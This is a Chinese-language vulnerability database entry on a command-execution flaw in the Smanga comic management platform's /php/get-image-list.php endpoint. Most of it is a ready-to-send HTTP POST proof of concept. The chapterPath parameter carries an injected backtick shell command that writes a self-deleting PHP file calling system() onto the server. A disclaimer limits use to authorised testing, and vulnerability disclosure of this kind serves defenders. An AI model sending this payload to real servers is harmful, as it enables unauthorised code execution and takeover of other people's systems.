---
title: Smanga动漫管理平台 /php/get-image-list.php 命令执行漏洞
cve: ''
severity: 高危
type: AI,命令执行
vendor: ''
product: Smanga动漫管理平台
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/OFZuN8RjpZQ0DQIvBz9KoUlBmhw7UlzcJ_XlDrx5RSD77NwEZhGuXEc2lL1y9pbBR1oBTllW8laKtc1Ms6Tq_F60bzpjWZjw-f9Wa0tSqNvXbxshrA7BHUgChtgcCg
references:
- https://github.com/lkw199711/smanga/issues/100
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/smanga/smanga%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2119614.html
---

# Smanga动漫管理平台 /php/get-image-list.php 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OFZuN8RjpZQ0DQIvBz9KoUlBmhw7UlzcJ_XlDrx5RSD77NwEZhGuXEc2lL1y9pbBR1oBTllW8laKtc1Ms6Tq_F60bzpjWZjw-f9Wa0tSqNvXbxshrA7BHUgChtgcCg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：AI,命令执行
- **影响产品**：Smanga动漫管理平台
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

Smanga动漫管理平台的/php/get-image-list.php文件存在命令执行漏洞，攻击者可以通过该漏洞在服务器上执行任意命令，进一步控制服务器。

## PoC

```http
POST /php/get-image-list.php HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 112
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux i686 on x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/53.0.2820.59 Safari/537.36
Accept-Encoding: gzip
Connection: close

chapterType=7z&chapterPath=`echo "<?php system('(echo+b778fbFb7f7C8CAa)');unlink(__FILE__);?>" > jhrud6438g.php`
```

独立文件：[`pocs/2026/2026_smanga动漫管理平台-php-get-image-list-php-命令执行漏洞.http`](../../pocs/2026/2026_smanga动漫管理平台-php-get-image-list-php-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/lkw199711/smanga/issues/100
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/smanga/smanga%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2119614.html
